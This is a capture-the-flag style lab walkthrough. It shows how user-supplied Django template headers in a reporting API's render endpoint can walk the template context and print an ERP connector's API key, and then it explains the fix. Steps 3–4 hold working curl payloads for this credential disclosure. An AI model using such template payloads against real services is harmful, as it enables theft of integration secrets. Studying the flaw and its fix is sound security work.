# Walkthrough: Report API fields (REST-04)

**Engine:** Django Templates 5.2.19 on Python 3.12 (worker `api-report-fields`) · **Account:** `leo.martins` ·
**API:** REST, `http://127.0.0.1:8580/api/v2`

## 1. Render a report

Sign in as `leo.martins` and copy the key from **My account → API access**. `GET /api/v2/reports` lists the
saved reports; report 1 is *Aged receivables*. Render it with a header:

```bash
curl -s http://127.0.0.1:8580/api/v2/reports/1/render -H "X-API-Key: <your key from /account>" \
  -H "Content-Type: application/json" -d '{"header":"<h1>{{ report.name }}</h1>"}'
```

```json
{"dataset":"invoices","generated_at":"2026-12-03T07:50:33Z","id":1,"name":"Aged receivables","period":"December 2026","row_count":58}
```

There is no rendered header in the answer.

## 2. Ask for the field

`/api/openapi.json` documents a `fields` query parameter for this operation: *Available: id, name,
description, dataset, period, row_count, generated_at, layout, header_html … header_html (the rendered header)
is computed only when requested.* The description also names the header fields, including
`{{ org.settings.timezone }}`.

```bash
curl -s 'http://127.0.0.1:8580/api/v2/reports/1/render?fields=id,name,header_html' \
  -H "X-API-Key: <your key from /account>" -H "Content-Type: application/json" \
  -d '{"header":"<h1>{{ report.name }}</h1><p>{{ org.name }} &middot; {{ org.settings.timezone }}</p>"}'
```

```json
{"header_html":"<h1>Aged receivables</h1><p>Kestrel Ridge Distribution Ltd &middot; Europe/London</p>","id":1,"name":"Aged receivables"}
```

## 3. Explore the context

Django templates cannot call arbitrary code, but they print anything they are given. Look at `org.settings`:

```bash
curl -s 'http://127.0.0.1:8580/api/v2/reports/1/render?fields=header_html' \
  -H "X-API-Key: <your key from /account>" -H "Content-Type: application/json" \
  -d '{"header":"{{ org.settings }} | {{ org.settings.connectors }}"}'
```

```json
{"header_html":"en-GB, Europe/London, GBP | {&#x27;erp&#x27;: &lt;Connector: SAP S/4HANA Cloud (connected)&gt;, &#x27;wms&#x27;: &lt;Connector: Manhattan WMS (connected)&gt;}"}
```

The settings object holds the workspace's integration connectors. A connector keeps its credentials with it:

```bash
curl -s 'http://127.0.0.1:8580/api/v2/reports/1/render?fields=header_html' \
  -H "X-API-Key: <your key from /account>" -H "Content-Type: application/json" \
  -d '{"header":"{{ org.settings.connectors.erp.credentials }}"}'
```

```json
{"header_html":"{&#x27;client_id&#x27;: &#x27;krd-reporting&#x27;, &#x27;api_key&#x27;: &#x27;erp-09323534db72a5212f9b1ac6&#x27;}"}
```

## 4. Disclose the key

```bash
curl -s 'http://127.0.0.1:8580/api/v2/reports/1/render?fields=id,name,header_html' \
  -H "X-API-Key: <your key from /account>" -H "Content-Type: application/json" \
  -d '{"header":"{{ org.settings.connectors.erp.credentials.api_key }}"}'
```

```json
{"header_html":"erp-09323534db72a5212f9b1ac6","id":1,"name":"Aged receivables"}
```

The lab page reports *The report.render output disclosed the ERP integration key held in the template context*.
The key changes with every reset.

## 5. Why it works

`vulnerable_render()` renders your header with the reporting service's own `Organisation` object. Its
`settings.connectors` dictionary holds `Connector` objects, and each connector's `credentials` dictionary holds
the ERP API key. Django's template language resolves attributes and dictionary keys, so any path the header
names is printed.

## 6. The fix

Switch to the patched build and repeat step 4: `header_html` is empty. `secure_render()` passes a view model of
display strings (the report fields, the organisation's name, legal name and website, and a settings dictionary
of locale, timezone and currency); no connector and no credential is reachable. Legitimate headers such as the
one in step 2 render the same as before.
